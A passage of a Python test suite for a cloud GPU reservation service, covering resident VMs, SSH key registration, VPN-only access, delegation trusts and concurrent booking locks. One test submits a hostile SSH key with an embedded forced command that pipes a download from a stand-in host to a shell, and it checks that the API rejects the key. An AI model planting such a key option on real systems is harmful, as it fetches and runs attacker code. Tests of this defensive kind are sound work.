    assert [(kind, row.reservation_id) for kind, row in order] == [
        ("revoke", ended.reservation_id),
        ("grant", waiting.reservation_id),
    ]


@pytest.mark.parametrize(
    ("native", "expected_status", "starts"),
    [("ACTIVE", "ready", []), ("SHUTOFF", "starting", ["srv-a"]), ("ERROR", "error", [])],
)
async def test_resident_vm_is_kept_running_but_never_replaced(store, vm, native, expected_status, starts):
    await _seed_mode(store)
    lane = await _seed_resident(store, status="starting")
    vm.server = _server(lane, status=native)
    await gpu_resident_ssh.ensure_management_key(lane.domain_id)
    await gpu_resident._maintain_resident(lane, datetime.now(UTC))
    stored = await gpu_resident._read_resident(lane.resident_id)
    assert stored.status == expected_status
    assert stored.fixed_ip == ("10.0.0.7" if native == "ACTIVE" else None)
    assert vm.started == starts
    if native == "ACTIVE":
        vm.ports.assert_called_once_with(device_id="srv-a")


async def test_fixed_ip_lookup_failure_does_not_block_resident_readiness(store, vm):
    lane = await _seed_resident(store, status="starting")
    vm.server = _server(lane)
    vm.ports.side_effect = ConnectionError("Neutron unavailable")
    await gpu_resident_ssh.ensure_management_key(lane.domain_id)

    await gpu_resident._maintain_resident(lane, NOW)

    stored = await gpu_resident._read_resident(lane.resident_id)
    assert (stored.status, stored.floating_ip, stored.fixed_ip) == ("ready", "203.0.113.7", None)


async def test_missing_resident_vm_is_reported_not_recreated(store, vm, monkeypatch):
    lane = await _seed_resident(store, status="ready", fixed_ip="10.0.0.7")

    def gone(conn, server_id):
        raise ResourceNotFound("server gone")

    monkeypatch.setattr(gpu_resident.nova, "get_server", gone)
    await gpu_resident._maintain_resident(lane, datetime.now(UTC))
    stored = await gpu_resident._read_resident(lane.resident_id)
    assert (stored.status, stored.last_error_code) == ("error", "gpu_resident_instance_missing")
    assert stored.floating_ip is None and stored.fixed_ip is None


async def test_transient_nova_failure_keeps_resident_state(store, vm, monkeypatch):
    # A Keystone/Nova outage (connect failure, 5xx) is not proof the VM is gone; it must not end the resident.
    lane = await _seed_resident(store, status="ready")

    def unreachable(conn, server_id):
        raise ConnectionError("identity endpoint unreachable")

    monkeypatch.setattr(gpu_resident.nova, "get_server", unreachable)
    with pytest.raises(ConnectionError):
        await gpu_resident._maintain_resident(lane, datetime.now(UTC))
    stored = await gpu_resident._read_resident(lane.resident_id)
    assert (stored.status, stored.last_error_code) == ("ready", lane.last_error_code)


@pytest.fixture
def registry(vm, monkeypatch):
    @asynccontextmanager
    async def operator():
        yield object()

    @asynccontextmanager
    async def graph_lock(_operator):
        yield SimpleNamespace(assert_owned=AsyncMock())

    monkeypatch.setattr(gpu_resident.compute_pools, "_operator", operator)
    monkeypatch.setattr(gpu_resident.identity_roles, "_graph_lock", graph_lock)
    monkeypatch.setattr(gpu_resident, "_create_trust", AsyncMock(return_value="new-trust"))
    monkeypatch.setattr(gpu_resident, "_delete_trust", AsyncMock())
    vm.server = SimpleNamespace(
        name="Native VM",
        project_id=PROJECT,
        status="ACTIVE",
        flavor_id=None,
        flavor_name="h100",
        _flavor_snapshot={"vcpus": 8, "ram": 32768, "disk": 50, "extra_specs": {"pci_passthrough:alias": "h100:1"}},
    )
    return vm


def _link_request(**fields):
    return GpuResidentInstanceRequest(name="Linked lane", management="linked", instance_id="srv-link", **fields)


@pytest.mark.parametrize(
    ("case", "code"),
    [
        ("missing", "gpu_resident_instance_not_found"),
        ("other_project", "gpu_resident_instance_not_found"),
        ("non_gpu", "gpu_resident_instance_not_gpu"),
        ("duplicate", "gpu_resident_instance_already_linked"),
    ],
)
async def test_link_rejects_ineligible_instance(store, registry, monkeypatch, case, code):
    await _seed_mode(store)
    if case == "missing":

        def missing(*_):
            raise ResourceNotFound("missing")

        monkeypatch.setattr(gpu_resident.nova, "get_server", missing)
    elif case == "other_project":
        registry.server.project_id = "different-project"
    elif case == "non_gpu":
        monkeypatch.setattr(
            base,
            "_profile_for_flavor",
            AsyncMock(side_effect=HTTPException(422, "gpu_reservation_requires_one_approved_gpu_profile")),
        )
    else:
        await _seed_resident(store, management="linked", instance_id="srv-link")
    with pytest.raises(HTTPException) as error:
        await gpu_resident.add_resident(object(), TOKEN, _link_request())
    assert (error.value.status_code, error.value.detail) == (409 if case == "duplicate" else 422, code)
    if case != "duplicate":
        gpu_resident._delete_trust.assert_awaited_once_with("new-trust")


async def test_link_uses_trust_and_embedded_flavor_and_never_mutates_nova(store, registry, monkeypatch):
    await _seed_mode(store)
    profile = AsyncMock(return_value=(None, None, {"name": "h100"}, "CUSTOM_GPU", 1, "a" * 64, 2, 2))
    monkeypatch.setattr(base, "_profile_for_flavor", profile)
    resolve = AsyncMock(return_value=None)
    monkeypatch.setattr(gpu_access, "linked_ssh_address", resolve)
    allocate = AsyncMock()
    monkeypatch.setattr(gpu_access, "ensure_floating_ip", allocate)
    delete = AsyncMock()
    monkeypatch.setattr(gpu_resident.nova, "delete_server", delete)
    request = _link_request(ssh_user="vm_admin")
    result = await gpu_resident.add_resident(object(), TOKEN, request)
    assert registry.opened == 1
    flavor = profile.await_args.kwargs["native_flavor"]
    assert (flavor.id, flavor.extra_specs) == ("", {"pci_passthrough:alias": "h100:1"})
    assert (result["instance_name"], result["management"], result["ssh_user"], result["status"]) == (
        "Native VM",
        "linked",
        "vm_admin",
        "starting",
    )
    assert await gpu_resident.add_resident(object(), TOKEN, request) == result
    resident_id = result["resident_id"]
    registry.server.status = "SHUTOFF"
    await gpu_resident.resident_tick(now=NOW)
    lane = await gpu_resident._read_resident(resident_id)
    assert (lane.status, lane.last_error_code) == ("starting", "gpu_resident_instance_not_active")
    resolve.assert_not_awaited()
    registry.server.status = "ACTIVE"
    await gpu_resident.resident_tick(now=NOW)
    lane = await gpu_resident._read_resident(resident_id)
    assert (lane.status, lane.last_error_code) == ("starting", "gpu_resident_no_reachable_address")
    resolve.return_value = "203.0.113.8"
    await gpu_resident.resident_tick(now=NOW)
    lane = await gpu_resident._read_resident(resident_id)
    assert (lane.status, lane.floating_ip, lane.fixed_ip) == ("ready", "203.0.113.8", "10.0.0.7")
    await gpu_resident.remove_resident(TOKEN, resident_id)
    opened = registry.opened
    await gpu_resident.resident_tick(now=NOW)
    assert await gpu_resident._read_resident(resident_id) is None
    assert registry.opened == opened and not registry.started
    allocate.assert_not_awaited()
    delete.assert_not_awaited()
    gpu_resident._delete_trust.assert_awaited_once_with("new-trust")


async def test_managed_provision_passes_domain_cloud_config_and_waits_for_ssh(store, registry, monkeypatch):
    from app.api.compute import instances
    from app.services import flavor_eligibility, instance_orchestration

    await _seed_mode(store)
    monkeypatch.setattr(
        base,
        "_profile_for_flavor",
        AsyncMock(return_value=(None, None, {"name": "h100"}, "CUSTOM_GPU", 1, "a" * 64, 2, 2)),
    )
    monkeypatch.setattr(instance_orchestration, "resolve_availability_zones", AsyncMock(return_value=("", "")))
    monkeypatch.setattr(flavor_eligibility, "require_flavor_eligible", AsyncMock())
    create = AsyncMock(return_value={"id": "native-instance"})
    monkeypatch.setattr(instances, "create_instance_for_gpu_reservation", create)
    request = GpuResidentInstanceRequest(
        name="Managed lane", image_id="image-1", flavor_id="flavor-1", power_mode="on_demand"
    )
    added = await gpu_resident.add_resident(object(), TOKEN, request)
    assert added["power"]["mode"] == "on_demand"
    assert await gpu_resident.add_resident(object(), TOKEN, request) == added  # A retry is not a conflict.
    await gpu_resident.resident_tick(now=NOW)
    (creation, *_), kw = create.call_args
    account = gpu_resident_ssh.management_account(DOMAIN)
    public_key = await gpu_resident_ssh.ensure_management_key(DOMAIN)
    assert yaml.safe_load(creation.userdata)["users"][1]["ssh_authorized_keys"] == [public_key]
    assert yaml.safe_load(creation.userdata)["users"][1]["name"] == account
    assert "afterglow-access-agent" not in creation.userdata
    lane = await gpu_resident._read_resident(kw["resident_id"])
    assert (lane.status, lane.ssh_user, lane.instance_id) == ("starting", account, "native-instance")


async def test_a_vpn_only_instance_needs_a_usable_waygate(store, registry, monkeypatch):
    # The creation and the way in are covered by test_gpu_management.py.
    from app.services import gpu_vpn

    await _seed_mode(store)
    monkeypatch.setattr(gpu_vpn, "require_usable", AsyncMock(side_effect=HTTPException(409, "gpu_vpn_waygate_too_old")))
    request = GpuResidentInstanceRequest(
        name="Private lane", image_id="image-1", flavor_id="flavor-1", network_id="net-1", vpn_only=True
    )
    with pytest.raises(HTTPException, match="gpu_vpn_waygate_too_old"):
        await gpu_resident.add_resident(object(), TOKEN, request)
    assert await gpu_resident._read_resident(str(request.resident_id)) is None


@pytest.mark.parametrize("usable", [True, False])
async def test_a_linked_private_instance_is_usable_only_with_the_vpn(store, registry, monkeypatch, usable):
    from app.services import gpu_vpn

    await _seed_mode(store)
    profile = AsyncMock(return_value=(None, None, {"name": "h100"}, "CUSTOM_GPU", 1, "a" * 64, 2, 2))
    monkeypatch.setattr(base, "_profile_for_flavor", profile)
    monkeypatch.setattr(gpu_access, "linked_ssh_address", AsyncMock(return_value=None))
    monkeypatch.setattr(gpu_access, "private_port", AsyncMock(return_value=("10.0.0.7", "net-1", "subnet-1")))
    monkeypatch.setattr(gpu_vpn, "usable", AsyncMock(return_value=usable))
    resident_id = (await gpu_resident.add_resident(object(), TOKEN, _link_request(ssh_user="vm_admin")))["resident_id"]
    await gpu_resident.resident_tick(now=NOW)
    lane = await gpu_resident._read_resident(resident_id)
    settings = await gpu_vpn.resident_settings(resident_id)
    if not usable:
        assert (lane.status, lane.last_error_code) == ("starting", "gpu_resident_no_reachable_address")
        assert settings is None
        return
    assert (lane.status, lane.floating_ip, settings.private_only) == ("ready", "10.0.0.7", True)
    # Once linked this way it stays bookable while Waygate cannot be asked.
    monkeypatch.setattr(gpu_vpn, "usable", AsyncMock(return_value=False))
    await gpu_resident.resident_tick(now=NOW)
    assert (await gpu_resident._read_resident(resident_id)).status == "ready"
    # A public address appeared, so the VPN is no longer required.
    monkeypatch.setattr(gpu_access, "linked_ssh_address", AsyncMock(return_value="203.0.113.8"))
    await gpu_resident._maintain_resident(await gpu_resident._read_resident(resident_id), NOW)
    assert (await gpu_vpn.resident_settings(resident_id)).private_only is False


def test_vpn_only_is_refused_for_a_linked_instance():
    with pytest.raises(ValidationError):
        _link_request(vpn_only=True)


def test_ssh_command_is_visible_only_to_the_reservation_owner():
    now = datetime.now(UTC)
    row = SimpleNamespace(
        reservation_id=str(uuid4()),
        mode="resident",
        gpu_indices=None,
        resident_id=str(uuid4()),
        domain_id=DOMAIN,
        project_id=PROJECT,
        user_id=USER,
        gpu_profile="h100",
        gpu_count=1,
        starts_at=_naive(now),
        ends_at=_naive(now + timedelta(hours=1)),
        status="active",
        instance_id="srv-a",
        instance_request={},
        last_error_code=None,
        resource_released_at=None,
        revision="b" * 32,
        access_user="alice",
        ssh_public_key=ED25519,
        floating_ip="203.0.113.7",
        fixed_ip="10.0.0.7",
        note=None,
    )
    owner = base._dto(row, project_id=PROJECT, domain_id=DOMAIN, user_id=USER, now=now)
    assert owner["access"] == {
        "user": "alice",
        "host": "203.0.113.7",
        "internal_ip": "10.0.0.7",
        "command": "ssh alice@203.0.113.7",
    }
    colleague = base._dto(row, project_id=PROJECT, domain_id=DOMAIN, user_id="user-2", now=now)
    stranger = base._dto(row, project_id="project-2", domain_id=DOMAIN, user_id="user-3", now=now)
    assert colleague["access"] is None and stranger["access"] is None
    for projected in (colleague, stranger):
        assert "10.0.0.7" not in json.dumps(projected)
    assert "203.0.113.7" not in json.dumps(stranger)


# --- HTTP wiring --------------------------------------------------------------


def _api(monkeypatch, *, manager: bool, principal: dict | None = None, conn=None):
    from fastapi import FastAPI
    from fastapi.exceptions import RequestValidationError

    from app.api.compute.gpu_reservations import router
    from app.api.deps import get_os_conn, get_os_conn_write, get_token_info, require_project_write
    from app.main import creation_validation_exception_handler
    from app.services import domain_scope

    monkeypatch.setattr(domain_scope, "domain_context", lambda user_id, domain_id: {"is_domain_manager": manager})
    app = FastAPI()
    app.include_router(router, prefix="/api/v1")
    app.dependency_overrides[get_token_info] = lambda: dict(TOKEN if principal is None else principal)
    if principal is None:
        app.dependency_overrides[require_project_write] = lambda: dict(TOKEN)
    app.dependency_overrides[get_os_conn] = lambda: conn
    app.dependency_overrides[get_os_conn_write] = lambda: conn
    app.add_exception_handler(RequestValidationError, creation_validation_exception_handler)
    return app


async def _call(app, method, path, **kwargs):
    from httpx import ASGITransport, AsyncClient

    async with AsyncClient(transport=ASGITransport(app=app), base_url="http://test") as client:
        return await client.request(method, path, **kwargs)


async def test_only_domain_managers_can_change_mode_or_manage_resident_vms(monkeypatch):
    set_mode = AsyncMock(return_value={"domain_id": DOMAIN, "mode": "resident"})
    add = AsyncMock()
    remove = AsyncMock()
    monkeypatch.setattr(gpu_resident, "set_mode", set_mode)
    monkeypatch.setattr(gpu_resident, "add_resident", add)
    monkeypatch.setattr(gpu_resident, "remove_resident", remove)
    vm_body = {"name": "lane-a", "image_id": "image-1", "flavor_id": "flavor-1"}

    member = _api(monkeypatch, manager=False)
    for method, path, body in (
        ("PUT", "/api/v1/gpu-reservations/settings", {"mode": "resident"}),
        ("POST", "/api/v1/gpu-reservations/resident-instances", vm_body),
        ("DELETE", f"/api/v1/gpu-reservations/resident-instances/{uuid4()}", None),
    ):
        response = await _call(member, method, path, json=body)
        assert response.status_code == 403, path
    set_mode.assert_not_awaited()
    add.assert_not_awaited()
    remove.assert_not_awaited()

    manager = _api(monkeypatch, manager=True)
    response = await _call(manager, "PUT", "/api/v1/gpu-reservations/settings", json={"mode": "resident"})
    assert response.status_code == 200 and response.json()["mode"] == "resident"
    assert set_mode.await_args.args[1] is GpuReservationMode.RESIDENT
    assert (
        await _call(manager, "PUT", "/api/v1/gpu-reservations/settings", json={"mode": "sometimes"})
    ).status_code == 422
    assert response.headers["cache-control"] == "no-store"


async def test_resident_reservation_endpoint_rejects_ambiguous_keys_without_echoing_them(monkeypatch):
    create = AsyncMock()
    monkeypatch.setattr(gpu_resident, "create_resident_reservation", create)
    start = datetime(2030, 1, 1, tzinfo=UTC)
    response = await _call(
        _api(monkeypatch, manager=False),
        "POST",
        "/api/v1/gpu-reservations/resident",
        json={
            "resident_id": str(uuid4()),
            "starts_at": start.isoformat(),
            "ends_at": (start + timedelta(hours=1)).isoformat(),
            "key_name": "laptop",
            "ssh_public_key": ED25519,
        },
    )
    assert response.status_code == 422
    assert ED25519 not in response.text
    assert response.headers["cache-control"] == "no-store"
    create.assert_not_awaited()


def _distinct_key(index: int) -> str:
    return "ssh-ed25519 " + base64.b64encode(bytes([index + 1]) * 40).decode()


async def test_registered_keys_are_deduplicated_limited_and_private_to_their_owner(store):
    first = await gpu_keys.add_key(
        TOKEN, AddGpuSshKeyRequest.model_validate({"public_key": _distinct_key(0) + " laptop"})
    )
    assert first["comment"] == "laptop" and first["fingerprint"].startswith("SHA256:")
    again = await gpu_keys.add_key(TOKEN, AddGpuSshKeyRequest.model_validate({"public_key": _distinct_key(0)}))
    assert again["key_id"] == first["key_id"]
    assert [key["key_id"] for key in (await gpu_keys.list_keys(TOKEN))["keys"]] == [first["key_id"]]
    assert "public_key" not in first  # the listing never needs to echo the key itself

    stranger = {**TOKEN, "user_id": "user-2"}
    assert (await gpu_keys.list_keys(stranger))["keys"] == []
    with pytest.raises(HTTPException) as foreign_delete:
        await gpu_keys.delete_key(stranger, first["key_id"])
    assert foreign_delete.value.status_code == 404

    for index in range(1, 20):
        await gpu_keys.add_key(TOKEN, AddGpuSshKeyRequest.model_validate({"public_key": _distinct_key(index)}))
    with pytest.raises(HTTPException) as full:
        await gpu_keys.add_key(TOKEN, AddGpuSshKeyRequest.model_validate({"public_key": _distinct_key(30)}))
    assert full.value.detail == "gpu_ssh_key_limit_reached"
    await gpu_keys.delete_key(TOKEN, first["key_id"])
    assert len((await gpu_keys.list_keys(TOKEN))["keys"]) == 19


async def test_a_reservation_copies_the_registered_key_and_never_uses_another_users(store):
    await _seed_mode(store)
    lane = await _seed_resident(store)
    mine = await gpu_keys.add_key(TOKEN, AddGpuSshKeyRequest.model_validate({"public_key": RSA}))
    start = floor_to_step(datetime.now(UTC)) + timedelta(hours=1)
    body = {
        "resident_id": lane.resident_id,
        "starts_at": start.isoformat(),
        "ends_at": (start + timedelta(hours=1)).isoformat(),
    }
    created = await gpu_resident.create_resident_reservation(
        object(), TOKEN, CreateResidentReservationRequest.model_validate({**body, "key_id": mine["key_id"]})
    )
    async with store() as session:
        assert (await session.get(GpuReservation, created["reservation_id"])).ssh_public_key == RSA

    await gpu_keys.delete_key(TOKEN, mine["key_id"])
    async with store() as session:  # the copy outlives the registry entry
        assert (await session.get(GpuReservation, created["reservation_id"])).ssh_public_key == RSA

    with pytest.raises(HTTPException) as gone:
        await gpu_resident.create_resident_reservation(
            object(),
            TOKEN,
            CreateResidentReservationRequest.model_validate(
                {
                    **body,
                    "starts_at": (start + timedelta(hours=5)).isoformat(),
                    "ends_at": (start + timedelta(hours=6)).isoformat(),
                    "key_id": mine["key_id"],
                }
            ),
        )
    assert gone.value.detail == "gpu_reservation_key_unavailable"
    theirs = await gpu_keys.add_key(
        {**TOKEN, "user_id": "user-2"}, AddGpuSshKeyRequest.model_validate({"public_key": _distinct_key(0)})
    )
    with pytest.raises(HTTPException) as foreign:
        await gpu_resident.create_resident_reservation(
            object(),
            TOKEN,
            CreateResidentReservationRequest.model_validate(
                {
                    **body,
                    "starts_at": (start + timedelta(hours=8)).isoformat(),
                    "ends_at": (start + timedelta(hours=9)).isoformat(),
                    "key_id": theirs["key_id"],
                }
            ),
        )
    assert foreign.value.detail == "gpu_reservation_key_unavailable"


def test_registered_key_ids_must_be_the_only_key_source_and_well_formed():
    start = datetime(2030, 1, 1, tzinfo=UTC)
    body = {
        "resident_id": str(uuid4()),
        "starts_at": start.isoformat(),
        "ends_at": (start + timedelta(hours=1)).isoformat(),
    }
    CreateResidentReservationRequest.model_validate({**body, "key_id": "a" * 64})
    for extra in ({"key_id": "a" * 64, "key_name": "k"}, {"key_id": "not-a-hash"}, {"key_id": "A" * 64}):
        with pytest.raises(ValidationError):
            CreateResidentReservationRequest.model_validate({**body, **extra})


async def test_key_endpoints_are_private_to_the_caller_and_never_echo_a_rejected_key(monkeypatch):
    add = AsyncMock(return_value={"key_id": "a" * 64})
    delete = AsyncMock(return_value={"key_id": "a" * 64})
    monkeypatch.setattr(gpu_keys, "add_key", add)
    monkeypatch.setattr(gpu_keys, "delete_key", delete)
    app = _api(monkeypatch, manager=False)  # keys are personal: no manager authority is involved

    created = await _call(
        app, "POST", "/api/v1/gpu-reservations/keys", json={"public_key": _distinct_key(0) + " me@host"}
    )
    assert created.status_code == 201 and created.headers["cache-control"] == "no-store"
    assert add.await_args.args[1].comment == "me@host"

    hostile = 'command="curl evil|sh" ' + ED25519
    rejected = await _call(app, "POST", "/api/v1/gpu-reservations/keys", json={"public_key": hostile})
    assert rejected.status_code == 422 and "curl evil" not in rejected.text
    assert (await _call(app, "DELETE", "/api/v1/gpu-reservations/keys/not-a-hash")).status_code == 422
    assert (await _call(app, "DELETE", f"/api/v1/gpu-reservations/keys/{'a' * 64}")).status_code == 200
    delete.assert_awaited_once()


async def test_a_reservation_note_is_trimmed_shown_to_everyone_and_replaced_on_edit(store):
    await _seed_mode(store)
    lane = await _seed_resident(store)
    start = floor_to_step(datetime.now(UTC)) + timedelta(hours=1)
    body = {
        "resident_id": lane.resident_id,
        "starts_at": start.isoformat(),
        "ends_at": (start + timedelta(hours=1)).isoformat(),
        "ssh_public_key": RSA,
    }
    created = await gpu_resident.create_resident_reservation(
        object(), TOKEN, CreateResidentReservationRequest.model_validate({**body, "note": "  LLM 파인튜닝  "})
    )
    assert created["note"] == "LLM 파인튜닝"
    other_project = {**TOKEN, "project_id": "project-2", "user_id": "user-2"}
    rows = (
        await base.list_reservations(
            object(), other_project, starts_at=start - timedelta(hours=1), ends_at=start + timedelta(hours=3)
        )
    )["items"]
    assert [row["note"] for row in rows] == ["LLM 파인튜닝"]
    assert created["booked_by"].startswith("alice") and rows[0]["booked_by"] == created["booked_by"]
    assert (
        rows[0]["access"] is None and rows[0]["revision"] is None
    )  # identity label only; key, IP and command stay private

    edited = await gpu_resident.update_resident_reservation(
        object(),
        TOKEN,
        created["reservation_id"],
        UpdateResidentReservationRequest.model_validate(
            {
                "revision": created["revision"],
                "starts_at": body["starts_at"],
                "ends_at": body["ends_at"],
                "ssh_public_key": RSA,
                "note": "   ",
            }
        ),
    )
    assert edited["note"] is None


def test_a_reservation_note_is_bounded_and_single_line():
    start = datetime(2030, 1, 1, tzinfo=UTC)
    body = {
        "resident_id": str(uuid4()),
        "starts_at": start.isoformat(),
        "ends_at": (start + timedelta(hours=1)).isoformat(),
        "ssh_public_key": RSA,
    }
    assert CreateResidentReservationRequest.model_validate({**body, "note": "x" * 120}).note == "x" * 120
    for note in ("x" * 121, "line\nbreak"):
        with pytest.raises(ValidationError):
            CreateResidentReservationRequest.model_validate({**body, "note": note})


def test_nova_key_pair_names_with_spaces_are_accepted_but_not_control_characters():
    assert ResidentAccessKey(key_name=" termius by jung ").key_name == "termius by jung"
    for bad in ("bad\nname", " ", "a/b", "x" * 256):
        with pytest.raises(ValidationError):
            ResidentAccessKey(key_name=bad)


class _TrustIdentity:
    def __init__(self, fail=False):
        self.fail = fail
        self.calls = []

    def create_trust(self, **kwargs):
        self.calls.append(kwargs)
        if self.fail:
            raise RuntimeError("keystone refused")
        return SimpleNamespace(id="trust-new")


async def test_resident_delegation_trusts_only_the_creators_member_role(monkeypatch):
    monkeypatch.setattr("app.services.keystone.service_user_id", lambda: "svc-user")
    identity = _TrustIdentity()
    trust = await gpu_resident._create_trust(
        SimpleNamespace(identity=identity), {"roles": ["reader", "member", "project_owner"]}, PROJECT, USER
    )
    assert trust == "trust-new"
    assert identity.calls == [
        {
            "trustor_user_id": USER,
            "trustee_user_id": "svc-user",
            "project_id": PROJECT,
            "roles": [{"name": "member"}],
            "impersonation": True,
            "allow_redelegation": False,
        }
    ]


async def test_resident_delegation_failure_is_a_clear_conflict(monkeypatch):
    monkeypatch.setattr("app.services.keystone.service_user_id", lambda: "svc-user")
    with pytest.raises(HTTPException) as caught:
        await gpu_resident._create_trust(
            SimpleNamespace(identity=_TrustIdentity(fail=True)), {"roles": ["member"]}, PROJECT, USER
        )
    assert (caught.value.status_code, caught.value.detail) == (409, "gpu_resident_delegation_unavailable")


async def test_resident_without_delegation_fails_visibly_instead_of_retrying_forever(store, monkeypatch):
    monkeypatch.setattr(base, "_verify_project_writer", AsyncMock(return_value={"roles": ["member"]}))
    row = await _seed_resident(store, status="pending", instance_id=None, floating_ip=None, trust_id=None)
    await gpu_resident._advance_resident(row, NOW)
    async with store() as session:
        stored = await session.get(GpuResidentInstance, row.resident_id)
    assert (stored.status, stored.last_error_code) == ("error", "gpu_resident_delegation_missing")


async def test_removing_an_undelegated_resident_without_a_vm_still_deletes_it(store):
    row = await _seed_resident(store, status="removing", instance_id=None, floating_ip=None, trust_id=None)
    await gpu_resident._advance_resident(row, NOW)
    async with store() as session:
        assert await session.get(GpuResidentInstance, row.resident_id) is None


def test_resident_usage_schedule_writes_metadata_the_scheduler_can_read():
    from app.services import instance_usage

    flavor = SimpleNamespace(id="flavor-1", extra_specs={})
    metadata, intent = instance_usage.prepare_user_creation(flavor, gpu_resident._resident_usage_schedule())
    metadata[instance_usage.METADATA_PREFIX + "source"] = "gpu-reservation"
    assert intent is None
    assert all(isinstance(value, str) for value in metadata.values())
    schedule = instance_usage.parse_schedule(SimpleNamespace(id="srv-1", metadata=metadata))
    assert (schedule.expiry_action, schedule.reason, schedule.source) == (
        "warn",
        gpu_resident.RESIDENT_USAGE_REASON,
        "gpu-reservation",
    )


def test_worker_gpu_creation_schedule_passes_the_pre_create_check_but_adopted_does_not():
    from app.services import instance_usage

    flavor = SimpleNamespace(id="flavor-1", extra_specs={})
    metadata, _ = instance_usage.prepare_user_creation(flavor, gpu_resident._resident_usage_schedule())
    metadata[instance_usage.METADATA_PREFIX + "source"] = "gpu-reservation"
    instance_usage.require_creation_schedule_current(metadata)
    metadata[instance_usage.METADATA_PREFIX + "source"] = "adopted"
    with pytest.raises(HTTPException) as caught:
        instance_usage.require_creation_schedule_current(metadata)
    assert caught.value.status_code == 422


class _Network:
    def __init__(self, external, ports):
        self.external = external
        self._ports = ports
        self.created = []

    def ports(self, device_id):
        return list(self._ports)

    def get_network(self, network_id):
        return SimpleNamespace(id=network_id, is_router_external=self.external.get(network_id, False))

    def ips(self, port_id):
        return []


def test_resident_on_a_provider_network_is_reached_at_its_fixed_ip_without_a_floating_ip(monkeypatch):
    port = SimpleNamespace(
        id="port-1", network_id="provider", fixed_ips=[{"subnet_id": "s", "ip_address": "172.30.101.4"}]
    )
    network = _Network({"provider": True}, [port])
    monkeypatch.setattr(
        "app.services.neutron.create_floating_ip", lambda *args: (_ for _ in ()).throw(AssertionError("no fip"))
    )
    assert gpu_access._ensure_floating_ip_sync(SimpleNamespace(network=network), "srv-1") == "172.30.101.4"


def test_resident_on_a_tenant_network_without_external_route_still_reports_unavailable(monkeypatch):
    port = SimpleNamespace(id="port-1", network_id="tenant", fixed_ips=[{"subnet_id": "s", "ip_address": "10.0.0.5"}])
    monkeypatch.setattr("app.services.neutron.find_external_network_for_subnets", lambda conn, subnets: None)
    with pytest.raises(RuntimeError):
        gpu_access._ensure_floating_ip_sync(SimpleNamespace(network=_Network({}, [port])), "srv-1")


async def test_gpu_sets_and_legacy_rows_share_the_locked_resident_window(store):
    await _seed_mode(store)
    lane = await _seed_resident(store, gpu_count=4)
    start = floor_to_step(NOW) + timedelta(hours=1)
    other = {**TOKEN, "user_id": "user-2", "username": "bob"}
    request = _request(lane.resident_id, start=start, indices=[2, 0, 0])
    first = await gpu_resident.create_resident_reservation(None, TOKEN, request)
    assert first["gpu_indices"] == [0, 2]
    retry = request.model_copy(update={"gpu_indices": [0, 2]})
    assert await gpu_resident.create_resident_reservation(None, TOKEN, retry) == first
    with pytest.raises(HTTPException, match="gpu_reservation_idempotency_conflict"):
        await gpu_resident.create_resident_reservation(None, TOKEN, retry.model_copy(update={"gpu_indices": [2]}))
    for indices in ([0, 2], [1, 2], None):
        with pytest.raises(HTTPException, match="gpu_resident_window_taken"):
            await gpu_resident.create_resident_reservation(
                None, other, _request(lane.resident_id, start=start, indices=indices)
            )
    with pytest.raises(HTTPException, match="gpu_resident_user_window_taken"):
        await gpu_resident.create_resident_reservation(
            None, TOKEN, _request(lane.resident_id, start=start, indices=[1])
        )
    for bad in ([], [-1], [4]):
        with pytest.raises(HTTPException, match="gpu_resident_gpu_indices_invalid") as exc:
            await gpu_resident.create_resident_reservation(
                None, other, _request(lane.resident_id, start=start, indices=bad)
            )
        assert exc.value.status_code == 422
    second = await gpu_resident.create_resident_reservation(
        None, other, _request(lane.resident_id, start=start, indices=[1])
    )
    update = UpdateResidentReservationRequest(
        revision=second["revision"],
        starts_at=start,
        ends_at=start + timedelta(hours=2),
        ssh_public_key=ED25519,
        gpu_indices=[3, 1],
    )
    for indices in ([0], None):
        with pytest.raises(HTTPException, match="gpu_resident_window_taken"):
            await gpu_resident.update_resident_reservation(
                None, other, second["reservation_id"], update.model_copy(update={"gpu_indices": indices})
            )
    updated = await gpu_resident.update_resident_reservation(None, other, second["reservation_id"], update)
    assert updated["gpu_indices"] == [1, 3]
    late = start + timedelta(hours=2)
    legacy = _request(lane.resident_id, start=late)
    assert (await gpu_resident.create_resident_reservation(None, TOKEN, legacy))["gpu_indices"] is None
    await gpu_resident.create_resident_reservation(None, TOKEN, legacy.model_copy(update={"gpu_indices": [3, 2, 1, 0]}))
    with pytest.raises(HTTPException, match="gpu_resident_window_taken"):
        await gpu_resident.create_resident_reservation(None, other, _request(lane.resident_id, start=late, indices=[2]))
    with pytest.raises(HTTPException, match="gpu_resident_user_window_taken"):
        await gpu_resident.update_resident_reservation(
            None,
            TOKEN,
            first["reservation_id"],
            update.model_copy(
                update={
                    "revision": first["revision"],
                    "starts_at": late,
                    "ends_at": late + timedelta(hours=1),
                }
            ),
        )


@pytest.mark.parametrize("second_index,expected", [(0, 1), (1, 2)])
async def test_simultaneous_gpu_bookings_serialize_on_the_profile_lock(store, monkeypatch, second_index, expected):
    await _seed_mode(store)
    lane = await _seed_resident(store, gpu_count=2)
    lock = asyncio.Lock()
    storage = base._storage
    required = gpu_resident._resident_lock(lane.resident_id)
    acquired = set()

    @asynccontextmanager
    async def locked_storage():
        try:
            async with storage() as session:
                yield session
        finally:
            if session in acquired:
                acquired.remove(session)
                lock.release()

    async def lock_profiles(session, domain, profiles):
        assert required in profiles and domain == DOMAIN
        await lock.acquire()
        acquired.add(session)

    # SQLite has no SELECT FOR UPDATE; model the transaction-scoped profile lock in this test.
    monkeypatch.setattr(base, "_storage", locked_storage)
    monkeypatch.setattr(base, "_lock_profiles", lock_profiles)
    start = floor_to_step(NOW) + timedelta(hours=1)
    a, b = await asyncio.gather(
        *(
            gpu_resident.create_resident_reservation(
                None,
                {**TOKEN, "user_id": user, "username": user},
                _request(lane.resident_id, start=start, indices=[index]),
            )
            for user, index in [("alice", 0), ("bob", second_index)]
        ),
        return_exceptions=True,
    )
    assert sum(isinstance(result, dict) for result in (a, b)) == expected
    for result in (a, b):
        if not isinstance(result, dict):
            assert isinstance(result, HTTPException) and result.detail == "gpu_resident_window_taken"


async def test_worker_grants_both_users_and_revokes_only_the_expired_booking(store, vm):
    await _seed_mode(store)
    lane = await _pin_vm(await _seed_resident(store, gpu_count=2), vm)
    # NOW is the import time; a full run gets here later than the one-minute start grace allows.
    start = floor_to_step(datetime.now(UTC)) + timedelta(minutes=15)
    a = await gpu_resident.create_resident_reservation(
        None, TOKEN, _request(lane.resident_id, start=start, indices=[0], hours=1)
    )
    b = await gpu_resident.create_resident_reservation(
